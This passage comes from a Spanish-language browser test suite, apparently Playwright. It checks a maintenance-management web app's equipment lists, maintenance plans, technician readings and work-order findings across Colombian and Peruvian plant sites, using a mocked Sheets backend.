        botones: [...document.querySelectorAll('#empHallazgosLista tbody tr:first-child button')].map(b => b.textContent.trim()).join(', ') };
    });

    // 3. Hallazgos "En orden": el de una orden eliminada vuelve a Abierto; el
    // de una orden que otro equipo creó después de la última lectura, no; y
    // si no se pueden leer las órdenes, no se reabre ninguno.
    const encabezadosOrden = fake.hoja(ids.ord, 'Ordenes')[0];
    const filaOrden = (num, estado) => encabezadosOrden.map(c => ({ NumeroOrden: num, Estado: estado, Equipo: 'JOY 3', Title: 'Válvula', TipoMantenimiento: 'Correctivo' })[c] || '');
    const hallazgos = fake.hoja(ids.ord, 'EmpalmeHallazgos');
    const encabezadosH = hallazgos[0];
    const filaH = (id, orden) => encabezadosH.map(c => ({ ID: id, Equipo: 'JOY 3', Descripcion: 'Hallazgo ' + id, Prioridad: 'Media', Estado: 'En orden', OrdenNumero: orden, RegistradoPor: 'Ana', FechaRegistro: '2026-10-01' })[c] || '');
    hallazgos.push(filaH('H-BORRADA', 'OT-BORRADA'), filaH('H-OTRO', 'OT-OTRO-EQUIPO'));
    fake.hoja(ids.ord, 'Ordenes').push(filaOrden('OT-OTRO-EQUIPO', 'Pendiente')); // está en Sheets, no en este equipo
    const estados = () => Object.fromEntries(fake.hoja(ids.ord, 'EmpalmeHallazgos').slice(1)
      .map(f => [f[encabezadosH.indexOf('ID')], f[encabezadosH.indexOf('Estado')] + ':' + f[encabezadosH.indexOf('OrdenNumero')]]));
    const abrirEmpalme = () => p.evaluate(async () => {
      _invalidarCacheHoja(SH.empalmeHallazgos);
      await inicializarPanelEmpalme();
      empMostrarSubTab('hallazgos');
      const fila = id => [...document.querySelectorAll('#empHallazgosLista tbody tr')].find(tr => tr.textContent.includes('Hallazgo ' + id));
      return {
        memoria: Object.fromEntries(_emp.hallazgos.filter(h => h.ID.startsWith('H-')).map(h => [h.ID, h.Estado])),
        crearOrdenBorrada: !!fila('H-BORRADA') && /Crear orden/.test(fila('H-BORRADA').textContent),
      };
    });
    fallanOrdenes = true;
    out.sinLectura = { pantalla: await abrirEmpalme(), hoja: estados() };
    fallanOrdenes = false;
    out.conLectura = { pantalla: await abrirEmpalme(), hoja: estados() };
    out.errs = errs;
    await ctx.close();

    check('Empalme (bodega): la misma lista otra vez solo carga lo nuevo, avisa cuáles ya estaban y el stock no se duplica',
      /Listo: 2 productos cargados/.test(out.bodega.primera.msg) && !/ya se cargaron antes/.test(out.bodega.primera.pregunta)
      && /¿Cargar 1 producto/.test(out.bodega.segunda.pregunta) && /ya se cargaron antes y no se vuelven a cargar: FIL-01, ACE-02/.test(out.bodega.segunda.pregunta)
      && /Listo: 1 producto cargado/.test(out.bodega.segunda.msg) && /No se repitieron los que ya estaban: FIL-01, ACE-02/.test(out.bodega.segunda.msg)
      && out.bodega.tercera.pregunta === '' && /Todos esos productos ya se cargaron como inventario inicial \(FIL-01, ACE-02\); no se cargó nada otra vez/.test(out.bodega.tercera.msg)
      && out.bodega.tercera.filasQuedan === 2
      && out.bodega.stock === 'ACE-02=20, FIL-01=4, GRA-03=2' && out.bodega.movimientos === 3, out.bodega);
    check('Empalme (hallazgos): con Sheets lento, la fila dice "Creando orden…" y un segundo toque no crea otra orden',
      out.doble.botones === 'Creando orden… (deshabilitado)' && out.doble.ventanas === 0 && out.doble.ordenes === 1
      && out.doble.hallazgo.estado === 'En orden' && out.doble.hallazgo.conOrden && out.doble.hallazgo.botones === 'Resuelto', out.doble);
    check('Empalme (hallazgos): el de una orden eliminada vuelve a Abierto con "Crear orden"; el de una orden de otro equipo no cambia; sin poder leer las órdenes no se reabre ninguno',
      out.sinLectura.hoja['H-BORRADA'] === 'En orden:OT-BORRADA' && out.sinLectura.pantalla.memoria['H-BORRADA'] === 'En orden'
      && out.conLectura.hoja['H-BORRADA'] === 'Abierto:' && out.conLectura.pantalla.memoria['H-BORRADA'] === 'Abierto' && out.conLectura.pantalla.crearOrdenBorrada
      && out.conLectura.hoja['H-OTRO'] === 'En orden:OT-OTRO-EQUIPO' && out.conLectura.pantalla.memoria['H-OTRO'] === 'En orden',
      { sinLectura: out.sinLectura, conLectura: out.conLectura });
    check('Empalme (segunda revisión): sin errores de JS', !out.errs.length, out.errs.slice(0, 2));
  }
  {
    // Lo que salió de revisar Zipaquirá 2 con sus bombas de vacío: la Hoja
    // de Vida por grupos y, en celular, llevando a la ficha del equipo
    // tocado; guardar horas base sin crear las pestañas de los informes por
    // horas ni prometer órdenes; y los secadores sin RPM.
    const abrir = async (sede, opciones) => {
      const fake = sheetsEnMemoria();
      const ctx = await b.newContext({ serviceWorkers: 'block', ...opciones });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      await ctx.addInitScript(sede => {
        sessionStorage.setItem('gUser', JSON.stringify({ name: 'Ana Prueba', email: 'ana@x', initials: 'AP' }));
        sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
        sessionStorage.setItem('operacionAutenticada', sede); try { localStorage.setItem('operacionActual', sede); } catch (e) {}
      }, sede);
      const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(2500);
      return { fake, ctx, p, errs, id: await p.evaluate(s => OPERACIONES[s].spreadsheetId, sede) };
    };
    const guardarHoraBase = (p, sede, equipo) => p.evaluate(async ([sede, equipo]) => {
      abrirPlanMantenimiento(sede); pmMostrarSubTab('configinformes');
      for (let i = 0; i < 50 && !document.querySelector('#pmHoraBaseContenido .pm-hora-base'); i++) await new Promise(x => setTimeout(x, 100));
      document.querySelector(`#pmHoraBaseContenido .pm-hora-base[data-equipo="${equipo}"]`).value = '15000';
      await pmGuardarHoraBase();
      return document.getElementById('pmHoraBaseMsg').textContent;
    }, [sede, equipo]);
    const informes = (fake, id) => ['InformeTrimestralEstado', 'InformeSemestralEstado', 'InformeAnualEstado'].map(n => fake.hoja(id, n).length);
    const out = {};
    {
      const { fake, ctx, p, errs, id } = await abrir('zipaquira2', { viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
      await p.evaluate(async () => {
        showPanel('historico'); document.getElementById('histSelectorVista').value = 'hvd'; histCambiarVista();
        for (let i = 0; i < 50 && !document.querySelector('#hvdListaEquipos .hvd-grupo'); i++) await new Promise(x => setTimeout(x, 100));
      });
      out.grupos = await p.evaluate(() => [...document.querySelectorAll('#hvdListaEquipos .hvd-grupo')].map(g => g.textContent).join(' | '));
      out.bajoBombas = await p.evaluate(() => {
        const g = [...document.querySelectorAll('#hvdListaEquipos .hvd-grupo')].find(x => x.textContent === 'Bombas de Vacío');
        const nombres = []; for (let e = g && g.nextElementSibling; e && !e.classList.contains('hvd-grupo'); e = e.nextElementSibling) nombres.push(e.textContent.trim());
        return nombres.length + ' ' + (nombres[0] || '');
      });
      const item = p.locator('#hvdListaEquipos > div[data-onclick]', { hasText: 'Secador Kaeser 1' }).first();
      await item.scrollIntoViewIfNeeded();
      await item.tap();
      await p.waitForTimeout(1500);
      out.alTocar = await p.evaluate(() => ({
        titulo: Math.round(document.getElementById('hvdTitulo').getBoundingClientRect().top),
        texto: document.getElementById('hvdTitulo').textContent.trim(),
        secadorSinRpm: !document.getElementById('hvd_rpm') && !!document.getElementById('hvd_potencia'),
      }));
      // Recargar el mismo equipo (como tras subir una foto) no mueve la vista.
      await p.evaluate(() => window.scrollBy(0, 300)); await p.waitForTimeout(300);
      const antes = await p.evaluate(() => Math.round(window.scrollY));
      await p.evaluate(() => hvdSeleccionarEquipo('Secador Kaeser 1')); await p.waitForTimeout(1000);
      out.recargaQuieta = Math.abs(await p.evaluate(() => Math.round(window.scrollY)) - antes) < 5;
      out.rpm = await p.evaluate(() => ['Secador Kaeser 1', 'Secador #4 - Hankinson', 'SCA1', 'JOY 2', 'BOMBA DE VACIO IR 6', 'ARRANCADOR CA1']
        .map(e => e + ':' + (_camposSpecsParaEquipo(e).some(c => c.col === 'RPM') ? 'RPM' : '-')).join(', '));
      out.z2msg = await guardarHoraBase(p, 'zipaquira2', 'BOMBA DE VACIO IR 4');
      const horas = fake.hoja(id, 'HorasEquipos');
      out.z2hora = (horas.find(f => f[0] === 'BOMBA DE VACIO IR 4') || [])[horas[0].indexOf('HoraBaseInformes')];
      out.z2informes = informes(fake, id);
      out.z2errs = errs;
      await ctx.close();
    }
    {
      const { fake, ctx, p, errs, id } = await abrir('zipaquira', { viewport: { width: 1366, height: 900 } });
      out.z1msg = await guardarHoraBase(p, 'zipaquira', 'CA1');
      const tri = fake.hoja(id, 'InformeTrimestralEstado');
      out.z1reinicio = (tri.find(f => f[0] === 'CA1') || [])[tri[0] ? tri[0].indexOf('UltimaGeneracionHoras') : -1];
      out.z1errs = errs;
      await ctx.close();
    }
    check('Hoja de Vida: la lista va por grupos (las 14 bombas bajo "Bombas de Vacío") y en celular tocar un equipo lleva a su hoja de vida, visible debajo del encabezado',
      out.grupos === 'Baja Presión | Alta Presión | Alta Presión Secadores | Baja Presión Secadores | Bombas de Vacío'
      && out.bajoBombas === '14 BOMBA DE VACIO IR 6' && /Secador Kaeser 1/.test(out.alTocar.texto)
      && out.alTocar.titulo >= 56 && out.alTocar.titulo < 160 && out.recargaQuieta, { grupos: out.grupos, bombas: out.bajoBombas, alTocar: out.alTocar, quieta: out.recargaQuieta });
    check('Hoja de Vida: los secadores de Zipaquirá 2 tampoco llevan RPM (como los de Zipaquirá); compresores y bombas sí',
      out.alTocar.secadorSinRpm && out.rpm === 'Secador Kaeser 1:-, Secador #4 - Hankinson:-, SCA1:-, JOY 2:RPM, BOMBA DE VACIO IR 6:RPM, ARRANCADOR CA1:-', out.rpm);
    check('Plan de Zipaquirá 2: guardar horas base no crea las pestañas de los informes por horas ni promete órdenes; Zipaquirá sigue reiniciando sus informes',
      out.z2msg === 'Horas base guardadas.' && out.z2hora === '15000' && out.z2informes.join(',') === '0,0,0'
      && /Recarga la página para que se generen las órdenes/.test(out.z1msg) && out.z1reinicio === '15000',
      { z2: [out.z2msg, out.z2hora, out.z2informes], z1: [out.z1msg, out.z1reinicio] });
    check('Zipaquirá 2 (tercera revisión): sin errores de JS', !out.z2errs.length && !out.z1errs.length, [...out.z2errs, ...out.z1errs].slice(0, 2));
  }
  {
    // Perú con su propia lista de equipos (36, de su plan de mantenimiento):
    // en la orden nueva, la salida de inventario, la Hoja de Vida y el Plan
    // de mantenimiento, en vez de la lista general o la de Zipaquirá.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext({ serviceWorkers: 'block', viewport: { width: 1366, height: 900 } });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    await ctx.addInitScript(() => {
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Ana Prueba', email: 'ana@x', initials: 'AP' }));
      sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
      sessionStorage.setItem('operacionAutenticada', 'peru'); try { localStorage.setItem('operacionActual', 'peru'); } catch (e) {}
    });
    const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(2500);
    const grupos = sel => [...document.querySelectorAll(sel + ' optgroup')].map(g => g.label);
    const out = await p.evaluate(async gruposSrc => {
      const grupos = eval(gruposSrc);
      showPanel('nueva'); inicializarCampoEquipo();
      const orden = { grupos: grupos('#f_equipo'), opciones: document.querySelectorAll('#f_equipo option[value]:not([value=""])').length,
        primera: (document.querySelector('#f_equipo optgroup option') || {}).textContent, valor: (document.querySelector('#f_equipo optgroup option') || {}).value };
      inventarioOperacionActual = 'peru'; invPoblarEquipos();
      const inv = { grupos: grupos('#invm_equipo'), tieneCE1: !!document.querySelector('#invm_equipo option[value="CE1"]') };
      showPanel('historico'); document.getElementById('histSelectorVista').value = 'hvd'; histCambiarVista();
      for (let i = 0; i < 50 && !document.querySelector('#hvdListaEquipos .hvd-grupo'); i++) await new Promise(x => setTimeout(x, 100));
      const hvd = [...document.querySelectorAll('#hvdListaEquipos .hvd-grupo')].length;
      abrirPlanMantenimiento('peru'); pmMostrarSubTab('configinformes');
      for (let i = 0; i < 50 && !document.querySelector('#pmHoraBaseContenido .pm-hora-base'); i++) await new Promise(x => setTimeout(x, 100));
      const plan = [...document.querySelectorAll('#pmHoraBaseContenido .pm-hora-base')].map(x => x.dataset.equipo);
      // Su Programa de Mantenimiento 2026 (192 actividades del Excel), sin
      // las pestañas de los informes por horas de Zipaquirá.
      pmMostrarSubTab('programa2026');
      for (let i = 0; i < 50 && !document.querySelector('#pmPrograma2026Contenido table'); i++) await new Promise(x => setTimeout(x, 100));
      const filas = [...document.querySelectorAll('#pmPrograma2026Contenido tbody tr')];
      const iCA1 = filas.findIndex(tr => tr.querySelector('strong')?.textContent === 'CA1');
      const filtros = filas.slice(iCA1).find(tr => tr.cells[0].textContent.trim() === 'Cambio de filtros primarios');
      const MESES = ['ENE', 'FEB', 'MAR', 'ABR', 'MAY', 'JUN', 'JUL', 'AGO', 'SEP', 'OCT', 'NOV', 'DIC'];
      const programa = {
        pestanas: [...document.querySelectorAll('#panel-planmantenimiento .inv-subtab')].filter(x => getComputedStyle(x).display !== 'none').map(x => x.dataset.pmtab).join(','),
        activa: document.getElementById('pmSub-programa2026').classList.contains('active'),
        sede: document.querySelector('#pmSub-programa2026 .pm-programa-sede').textContent,
        cabeceras: [...document.querySelectorAll('#pmPrograma2026Contenido thead th')].slice(0, 4).map(th => th.textContent.trim()).join(','),
        filas: filas.length, ca1: filas[iCA1]?.cells[0].textContent.trim(),
        mesesFiltros: filtros ? [...filtros.cells].slice(-12).map((td, i) => td.style.background.includes('pm-verde') ? MESES[i] : '').filter(Boolean).join(',') : null,
      };
      return { orden, inv, hvd, plan, programa };
    }, '(' + grupos.toString() + ')');
    const GRUPOS = 'Compresores de Alta,Compresores de Baja,Compresores de Emergencia,Compresores de Decorado,Secadores de Alta,Secadores de Baja,'
      + 'Secadores de Emergencia,Secadores de Decorado,Drycoolers,Bombas de Vacío,Sistema de Recirculación';
    check('Perú: la orden nueva lista sus 40 equipos por grupo, con el código como valor (CA1 — Hanwha 900 HP)',
      out.orden.grupos.join(',') === GRUPOS && out.orden.opciones === 40 && out.orden.primera === 'CA1 — Hanwha 900 HP' && out.orden.valor === 'CA1', out.orden);
    check('Perú: la salida de inventario, la Hoja de Vida y el Plan de mantenimiento usan los mismos equipos',
      out.inv.grupos.join(',') === GRUPOS + ',Sedes' && out.inv.tieneCE1 && out.hvd === 11
      && out.plan.length === 40 && out.plan.includes('BVP1') && out.plan.includes('BVS3') && !out.plan.includes('V1') && out.plan.includes('B5') && !out.plan.includes('COMPRESOR DE EMERGENCIA NX200'),
      { inv: out.inv, hvd: out.hvd, plan: out.plan.slice(0, 6).join(',') + ' … ' + out.plan.length });
    // 11 grupos + 36 equipos + 192 actividades; el Excel no trae responsable.
    check('Perú: el Plan muestra su Programa de Mantenimiento 2026 (192 actividades por equipo y mes), sin las pestañas de Zipaquirá',
      out.programa.pestanas === 'registro,programa2026,configinformes' && out.programa.activa && out.programa.sede === 'O-I PERU'
      && out.programa.cabeceras === 'Actividad,Documento / Registro,Frecuencia,ENE' && out.programa.filas === 11 + 36 + 192
      && out.programa.ca1 === 'CA1 — Hanwha 900 HP' && out.programa.mesesFiltros === 'ENE,JUL', out.programa);
    check('Perú: sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Perú: sus reportes técnicos son Compresores (Hanwha y Centac),
    // Máquinas de Formación y las lecturas con el formato de cada equipo,
    // como sus listas de SharePoint: Arrancadores, Secadores (Fusheng, IR,
    // Kaeser, Risheng), Drycoolers, Recirculación, Decorado, Emergencia y
    // Bombas de Vacío. Con sus 9 técnicos y a cualquier hora.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.peru.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; _aplicarRolUI();
      currentUser = { name: 'Ana Prueba', email: 'a@x' };
      operacionActual = 'peru'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.peru.spreadsheetId;
      showPanel('cronograma'); await espera(300);
      const out = {};
      out.tecnicos = [...document.querySelectorAll('#cronGrupoTecnicos .inv-subtab')].filter(x => getComputedStyle(x).display !== 'none').map(x => x.dataset.crontab).join(',');
      out.etiquetas = [...document.querySelectorAll('#cronGrupoTecnicos .inv-subtab[data-pestana-formato]')].map(x => x.textContent.trim()).join(',');
      const elegir = async (el, v) => { el = document.getElementById(el); el.value = v; el.dispatchEvent(new Event('change')); await espera(30); };
      const opciones = id => [...document.querySelectorAll(`#${id} option`)].filter(o => o.value).map(o => o.value).join(',');
      const grupos = id => [...document.querySelectorAll(`#${id} optgroup`)].map(g => g.label + ':' + g.children.length).join(' | ');
      const campos = k => [...document.querySelectorAll(`#${k}_campos [id^="${k}_"]`)].length;
      cronMostrarSubTab('compresores'); await espera(400);
      out.compresoresTecnicos = opciones('rc_tecnico');
      // Secadores: cada uno con su formato.
      cronMostrarSubTab('lsec'); await espera(400);
      out.secadores = { grupos: grupos('lsec_equipo'), tecnicos: opciones('lsec_tecnico'), fechaHoy: document.getElementById('lsec_fecha').value === _isoLocal(new Date()) };
      await elegir('lsec_equipo', 'SCB3');
      out.secadores.fusheng = { campos: campos('lsec'), formato: document.getElementById('lsec_formato').textContent, estado: opciones('lsec_FusEstado') };
      await elegir('lsec_tecnico', 'Otras'); document.getElementById('lsec_tecnicoOtro').value = 'Luis  Técnico';
      await guardarLecturaFormato('lsec');
      out.secadores.sinEstado = document.getElementById('lsec_msg').textContent;
      await elegir('lsec_FusEstado', 'Operando');
      document.getElementById('lsec_FusAmperimetro').value = 'abc';
      await guardarLecturaFormato('lsec');
      out.secadores.noNumero = document.getElementById('lsec_msg').textContent;
      document.getElementById('lsec_FusAmperimetro').value = '42.5';
      document.getElementById('lsec_FusTempSalidaAire').value = '4';
      await elegir('lsec_FusErrorHistorial', 'No');
      document.getElementById('lsec_FusInfoComplementaria').value = 'Sin novedad';
      await guardarLecturaFormato('lsec'); await espera(200);
      out.secadores.msg = document.getElementById('lsec_msg').textContent;
      document.getElementById('lsec_filtroDesde').value = _isoLocal(new Date()); renderTablaLecturasFormato('lsec');
      out.secadores.tabla = [...document.querySelectorAll('#lsec_tablaWrap tbody tr')].map(tr => [...tr.cells].slice(3, 6).map(c => c.textContent.trim()).join('/')).join(' | ');
      out.secadores.vista = _htmlDocumentoLecturaFormato(_pestanaFormato('lsec'), _lecturasFormato.lsec[0]);
      // Kaeser: su horómetro (horas de servicio) pasa al Plan.
      await elegir('lsec_equipo', 'SCB1A');
      out.secadores.kaeser = campos('lsec');
      await elegir('lsec_tecnico', 'Richard Irrazabal'); await elegir('lsec_KaeEstado', 'Operando');
      document.getElementById('lsec_KaeHorasServicio').value = '1200';
      await guardarLecturaFormato('lsec'); await espera(200);
      out.secadores.kaeserMsg = document.getElementById('lsec_msg').textContent;
      await elegir('lsec_equipo', 'SCA3A'); out.secadores.ir = campos('lsec');
      await elegir('lsec_equipo', 'SCE1'); out.secadores.sce1 = campos('lsec') + ' · ' + document.getElementById('lsec_formato').textContent;
      await elegir('lsec_equipo', 'SCDA'); out.secadores.risheng = campos('lsec');
      // Las demás pestañas: sus equipos por formato y cuántas variables lleva cada uno.
      const pestana = async (k, equipos) => {
        cronMostrarSubTab(k); await espera(300);
        const res = { grupos: grupos(k + '_equipo') };
        for (const e of equipos) { await elegir(k + '_equipo', e); res[e] = campos(k); }
        return res;
      };
      out.arrancadores = await pestana('larr', ['CA1']);
      out.arrancadores.equipos = opciones('larr_equipo');
      out.drycoolers = await pestana('ldry', ['D1']);
      out.recirculacion = await pestana('lrec', ['Sistema de Recirculación', 'B1']);
      await elegir('lrec_equipo', 'Sistema de Recirculación');
      out.recirculacion.bomba = document.getElementById('lrec_BdrBomba3').tagName + ':' + (document.querySelector('label[for="lrec_BdrBomba3"]') || {}).textContent;
      out.recirculacion.variables = _apartadosVariablesDe('peru').find(a => a.key === 'lrec').fuentes[0].campos('Sistema de Recirculación')
        .map(c => c.col.replace('Bdr', '') + (c.escala ? '(' + c.escala.join('/') + ')' : '')).join(',');
      out.decorado = await pestana('ldec', ['CD1', 'CD3']);
      out.emergencia = await pestana('leme', ['CE1', 'CE2']);
      out.vacio = await pestana('lvac', ['BVP1', 'BVS2']);
      out.vacio.id1 = document.querySelector('#lvac_campos #lvac_PneId1Status') ? 'pne' : (await elegir('lvac_equipo', 'BVP1'), document.getElementById('lvac_PneId1Status').tagName);
      // Decorado: CD1 (Curtis) guarda y su Total Runs pasa al Plan.
      cronMostrarSubTab('ldec'); await espera(300);
      await elegir('ldec_tecnico', 'Otras'); document.getElementById('ldec_tecnicoOtro').value = 'Luis Técnico';
      await elegir('ldec_equipo', 'CD1'); await elegir('ldec_CcdEstado', 'Operando'); await elegir('ldec_CcdNivelAceite', 'Medio');
      document.getElementById('ldec_CcdTotalRuns').value = '5300'; document.getElementById('ldec_CcdNetPressure').value = '110';
      await guardarLecturaFormato('ldec'); await espera(200);
      out.decoradoMsg = document.getElementById('ldec_msg').textContent;
      // Eliminar (admin): queda marcada, no se borra.
      const cod = _lecturasFormato.ldec[0].Codigo;
      _accionReporteTecnico('ldec', 'eliminar', cod); await espera(400);
      out.eliminada = !(_lecturasFormato.ldec || []).some(x => x.Codigo === cod);
      // Máquinas de Formación: la máquina se escribe y la sección también.
      cronMostrarSubTab('formacion'); await espera(400);
      const maquina = document.getElementById('rmf_maquina');
      out.formacion = { tipo: maquina.tagName };
      maquina.value = 'IS 3'; maquina.dispatchEvent(new Event('input')); await espera(30);
      out.formacion.seccion = document.getElementById('rmf_seccion').tagName;
      await elegir('rmf_tecnico', 'Otras'); document.getElementById('rmf_tecnicoOtro').value = 'Luis Técnico';
      document.getElementById('rmf_referencia').value = 'BOT-1'; document.getElementById('rmf_seccion').value = '4';
      await elegir('rmf_cavidades', '2'); document.getElementById('rmf_velocidad').value = '60';
      await guardarReporteMaquinasFormacion(); await espera(300);
      out.formacion.msg = document.getElementById('rmf_msg').textContent;
      // Dashboard: el cumplimiento de su reporte de compresores y de cada
      // pestaña de lecturas, por día.
      cronMostrarSubTab('dashboard');
      for (let i = 0; i < 50 && !/Cumplimiento/.test(document.getElementById('lsec_cumpResumen')?.textContent || ''); i++) await espera(100);
      const visible = el => !!el && getComputedStyle(el).display !== 'none';
      out.dashboard = { bloque: visible(document.getElementById('cronDashReportesWrap')),
        tarjetas: Object.keys(CUMPLIMIENTO_REPORTES_TECNICOS).filter(k => visible(document.getElementById(CUMPLIMIENTO_REPORTES_TECNICOS[k].resumen).closest('.card'))).join(','),
        formatos: [...document.querySelectorAll('#cronDashReportesWrap [data-cumplimiento-formato]')].filter(visible).map(t => t.dataset.cumplimientoFormato).join(','),
        secadores: document.getElementById('lsec_cumpResumen').textContent.replace(/\s+/g, ' ').trim() };
      // Variables: cada pestaña es un apartado; un secador grafica las variables numéricas de su formato.
      await _cargarGraficas();
      window.Chart = function (_c, cfg) { this.data = cfg.data; this.options = cfg.options; this.destroy = () => {}; this.resize = () => {}; };
      abrirVariables('lsec'); await espera(200);
      out.variables = { pestanas: [...document.querySelectorAll('#panel-variables .inv-subtab')].filter(x => x.style.display !== 'none').map(x => x.dataset.vartab).join(','),
        grupos: [...document.querySelectorAll('#varEquipo-lsec optgroup')].map(g => g.label + ':' + g.children.length).join(' | '),
        menu: _apartadosVariablesDe('peru').map(a => a.label).join(',') };
      document.getElementById('varEquipo-lsec').value = 'SCB3';
      document.getElementById('varDesde-lsec').value = _isoLocal(new Date()); document.getElementById('varHasta-lsec').value = _isoLocal(new Date());
      await variablesGraficar('lsec'); await espera(100);
      const titulos = [...document.querySelectorAll('#varGraficas-lsec .var-grid > div')].map(d => d.firstElementChild.textContent.trim());
      out.variables.graficas = _variablesCharts.length;
      out.variables.titulos = titulos.join(' | ');
      out.variables.amperimetro = (_variablesCharts[titulos.indexOf('Amperímetro [A]')] || { data: { datasets: [{ data: [] }] } }).data.datasets[0].data.join(',');
      out.variables.catalogo = _catalogoDeVariables().filter(f => f.equipo === 'SCB3').map(f => f.columna).join(',');
      // Zipaquirá no tiene estas pestañas: solo la de sus bombas de vacío.
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await inicializarPanelCronograma();
      out.zipaquira = [...new Set([...document.querySelectorAll('[data-pestana-formato]')].map(el => el.dataset.pestanaFormato))].join();
      return out;
    });
    const filaDe = (hoja, col, v) => { const f = fake.hoja(id, hoja); return (f.find(x => x[f[0].indexOf(col)] === v) || []).reduce((o, x, i) => (o[f[0][i]] = x, o), {}); };
    const sec = filaDe('LecturasSecadores', 'Equipo', 'SCB3');
    const dec = filaDe('LecturasDecorado', 'Equipo', 'CD1');
    const horas = fake.hoja(id, 'HorasEquipos');
    const horasDe = e => (horas.find(f => f[0] === e) || [])[1];
    const t9 = 'Carlos Delgado,Christian Jimenez,Delmi Barreto,Deyssi Chavez,Hernando Delgado,Jhon Ramirez,Jimmy Chavarry,Ricardo Porras,Richard Irrazabal,Otras';
    check('Perú: Reportes técnicos con Compresores, Formación y las lecturas por formato (Arrancadores, Secadores, Drycoolers, Recirculación, Decorado, Emergencia y Bombas de Vacío); Zipaquirá no las tiene (solo sus pestañas de bombas de vacío y vibraciones)',
      r.tecnicos === 'compresores,formacion,larr,lsec,ldry,lrec,ldec,leme,lvac'
      && r.etiquetas === 'Arrancadores,Secadores,Drycoolers,Recirculación,Decorado,Emergencia,Bombas de Vacío'
      && r.compresoresTecnicos === t9 && r.zipaquira === 'z1vac,z1vib,z1vdr,z1ter', { pestanas: r.tecnicos, etiquetas: r.etiquetas, zipaquira: r.zipaquira });
    check('Perú: Secadores por formato (Fusheng, IR, Kaeser, Risheng), cada uno con sus variables; pide el estado y que las mediciones sean números',
      r.secadores.grupos === 'Secador Fusheng:4 | Secador Ingersoll Rand / Emergencia:4 | Secador Kaeser:4 | Secador Risheng:2' && r.secadores.tecnicos === t9 && r.secadores.fechaHoy
      && r.secadores.fusheng.campos === 13 && /Secador Fusheng \(13 variables\)/.test(r.secadores.fusheng.formato) && r.secadores.fusheng.estado === 'Operando,No operando,En espera'
      && r.secadores.kaeser === 19 && r.secadores.ir === 10 && r.secadores.risheng === 4
      && r.secadores.sce1 === '10 · Formato: Secador Ingersoll Rand / Emergencia (10 variables)'
      && r.secadores.sinEstado === 'Completa el campo "Estado del equipo".' && /Amperímetro \[A\]" debe tener un número/.test(r.secadores.noNumero), r.secadores);
    check('Perú: la lectura de un secador se guarda en su hoja con sus columnas y el formato, se ve en la tabla y el documento, y las horas de servicio del Kaeser pasan al Plan',
      /^Lectura LSE-0001(-\w+)? de SCB3 guardada\. Quedaron 8 variables vacías\.$/.test(r.secadores.msg)
      && sec.FusEstado === 'Operando' && sec.FusAmperimetro === '42.5' && sec.FusErrorHistorial === 'No' && sec.FusInfoComplementaria === 'Sin novedad'
      && sec.Formato === 'Secador Fusheng' && sec.Tecnico === 'Otras' && sec.TecnicoOtro === 'Luis Técnico' && sec.Hora === '' && sec.Estado === 'Activo'
      && r.secadores.tabla === 'SCB3/Secador Fusheng/Luis Técnico' && /Amperímetro \[A\][\s\S]*42\.5/.test(r.secadores.vista) && /Sin novedad/.test(r.secadores.vista)
      && /Formato:<\/b> Secador Fusheng/.test(r.secadores.vista) && !/Voltímetro/.test(r.secadores.vista)
      && /Horas de SCB1A actualizadas/.test(r.secadores.kaeserMsg) && horasDe('SCB1A') === '1200',
      { msg: r.secadores.msg, fila: sec, tabla: r.secadores.tabla, kaeser: r.secadores.kaeserMsg, horas: horasDe('SCB1A') });
    check('Perú: Arrancadores, Drycoolers, Recirculación (presión de cada bomba en psi, graficada), Decorado, Emergencia y Bombas de Vacío con los equipos y las variables de cada formato',
      r.arrancadores.grupos === 'Arrancador Altronics:4' && r.arrancadores.CA1 === 6 && r.arrancadores.equipos === 'CA1,CA2,CB3,CB4'
      && r.drycoolers.grupos === 'Drycooler Güntner:4' && r.drycoolers.D1 === 14
      && r.recirculacion.grupos === 'Bombas de los drycoolers:1 | Variador de la bomba:4' && r.recirculacion['Sistema de Recirculación'] === 7 && r.recirculacion.B1 === 2
      && r.recirculacion.bomba === 'INPUT:Presión bomba 3 [psi]'
      && r.recirculacion.variables === 'PresionSalida,PresionEntrada,Bomba1,Bomba2,Bomba3,Bomba4,Bomba5'
      && r.decorado.grupos === 'Compresor FS Curtis (CD1 y CD2):2 | Compresor Ingersoll Rand (CD3):1' && r.decorado.CD1 === 29 && r.decorado.CD3 === 14
      && r.emergencia.grupos === 'Compresor Kaishan (CE1):1 | Compresor FS Curtis (CE2):1' && r.emergencia.CE1 === 31 && r.emergencia.CE2 === 31
      && r.vacio.grupos === 'Bomba de vacío Pneumofore:2 | Bomba de vacío Sullair:3' && r.vacio.BVP1 === 16 && r.vacio.BVS2 === 11 && r.vacio.id1 === 'INPUT',
      { arr: r.arrancadores, dry: r.drycoolers, rec: r.recirculacion, dec: r.decorado, eme: r.emergencia, vac: r.vacio });
